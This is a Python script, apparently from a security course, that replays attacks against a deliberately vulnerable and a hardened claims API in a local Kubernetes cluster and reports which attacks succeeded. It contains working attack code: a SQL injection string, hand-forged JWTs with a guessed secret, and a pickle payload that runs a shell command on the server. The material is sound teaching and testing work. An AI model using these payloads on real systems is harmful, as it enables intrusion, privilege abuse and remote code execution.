#!/usr/bin/env python3
"""Replay the Chapter 1 attacks against the running apps in the cluster (Chapter 5).

For each app (vulnerable, then hardened) this script reseeds the database, opens a
port-forward to the API, runs the attacks over plain HTTP and prints what happened.
Standard library only: no pip install needed on the laptop.

Usage:  python3 scripts/replay_attacks.py            (both apps)
        python3 scripts/replay_attacks.py hardened   (one app)

Three flaws are not visible over HTTP from outside (F01 password storage, F09 audit
records, F11 dependencies); apps/hardened/tests/test_attacks.py checks those.
"""

import base64
import hashlib
import hmac
import json
import pickle
import subprocess
import sys
import time
import urllib.error
import urllib.request

CONTEXT = "kind-owasp-gated-release"
APPS = {"vulnerable": ("claims-vulnerable", 18001), "hardened": ("claims-hardened", 18002)}


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def forge_token(claims: dict, key: str) -> str:
    """Sign an HS256 JWT by hand, the way an attacker would."""
    header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    body = b64url(json.dumps(claims).encode())
    signature = hmac.new(key.encode(), f"{header}.{body}".encode(), hashlib.sha256).digest()
    return f"{header}.{body}.{b64url(signature)}"


class RunId:
    """A pickle that, when loaded, runs the `id` command and returns its output as an
    imported claim (Chapter 1, attack 9). Harmless here; the point is that it runs at all."""

    def __reduce__(self):
        return (eval, ("[{'owner_id': 2, 'amount': '1.00', 'description': "
                       "__import__('subprocess').check_output(['id']).decode().strip()}]",))


def call(base, method, path, token=None, body=None):
    request = urllib.request.Request(base + path, method=method)
    if token:
        request.add_header("Authorization", f"Bearer {token}")
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        request.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(request, data=data, timeout=10) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode()


def login(base, user, password):
    status, text = call(base, "POST", "/auth/login", body={"username": user, "password": password})
    return json.loads(text)["access_token"]


def replay(base):
    """Run each attack; return rows of (flaw, attack, HTTP status, what came back, worked?)."""
    rows = []
    alice = login(base, "alice", "alice123")
    bob = login(base, "bob", "bob123")
    carol = login(base, "carol", "carol123")

    s, t = call(base, "GET", "/claims?status=" + urllib.parse.quote("x' OR '1'='1"), alice)
    owners = sorted({c["owner_id"] for c in json.loads(t)}) if s == 200 else []
    rows.append(("F05", "SQL injection: x' OR '1'='1", s, f"owners returned: {owners}", 1 in owners))

    s, t = call(base, "GET", "/claims/3", alice)
    rows.append(("F06", "alice reads bob's claim 3", s, t[:60], s == 200))

    s, t = call(base, "GET", "/auth/me", forge_token({"sub": "3", "role": "finance"}, "changeme"))
    rows.append(("F02", 'token forged with key "changeme"', s, t[:60], s == 200))

    s, t = call(base, "GET", "/auth/me", forge_token({"sub": "1", "role": "manager"}, "not-the-key"))
    rows.append(("F04", 'token signed with "not-the-key"', s, t[:60], s == 200))

    payload = json.loads(base64.urlsafe_b64decode(alice.split(".")[1] + "=="))
    rows.append(("F03", "login token has an expiry", "-", f"exp: {payload.get('exp', 'none')}", "exp" not in payload))

    s, t = call(base, "GET", "/claims/99999999999999999999", alice)
    rows.append(("F07", "error response leaks internals", s, f"{len(t.splitlines())} line(s)", "Traceback" in t))

    s, t = call(base, "POST", "/claims/3/approve", bob)
    rows.append(("F08", "bob approves his own claim 3", s, t[:60], s == 200))

    s, t = call(base, "POST", "/claims/import", carol, {"data": base64.b64encode(pickle.dumps(RunId())).decode()})
    ran = ""
    if s == 201:
        _, claim = call(base, "GET", "/claims/4", carol)
        ran = json.loads(claim).get("description", "")
    rows.append(("F10", "pickle upload runs `id` on the server", s, ran or t[:60], ran.startswith("uid=")))
    return rows


def run(app):
    namespace, port = APPS[app]
    kubectl = ["kubectl", "--context", CONTEXT, "-n", namespace]
    subprocess.run(kubectl + ["exec", "deploy/claims-api", "--", "python", "-m", "app.seed"],
                   check=True, capture_output=True)
    forward = subprocess.Popen(kubectl + ["port-forward", "svc/claims-api", f"{port}:8000"],
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        base = f"http://127.0.0.1:{port}"
        for _ in range(50):
            try:
                urllib.request.urlopen(base + "/health", timeout=1)
                break
            except OSError:
                time.sleep(0.2)
        rows = replay(base)
    finally:
        forward.terminate()
    worked = sum(1 for r in rows if r[4])
    print(f"\n=== {app} app ({namespace}): {worked} of {len(rows)} attacks worked ===")
    print(f"{'Flaw':<5} {'Attack':<40} {'HTTP':<5} {'Result':<9} What came back")
    for flaw, attack, status, seen, ok in rows:
        print(f"{flaw:<5} {attack:<40} {str(status):<5} {'WORKED' if ok else 'stopped':<9} {seen}")
    # Reset the data the attacks changed, so the next run starts clean.
    subprocess.run(kubectl + ["exec", "deploy/claims-api", "--", "python", "-m", "app.seed"],
                   check=True, capture_output=True)


if __name__ == "__main__":
    import urllib.parse  # noqa: F401  (used in replay)
    for name in (sys.argv[1:] or ["vulnerable", "hardened"]):
        run(name)
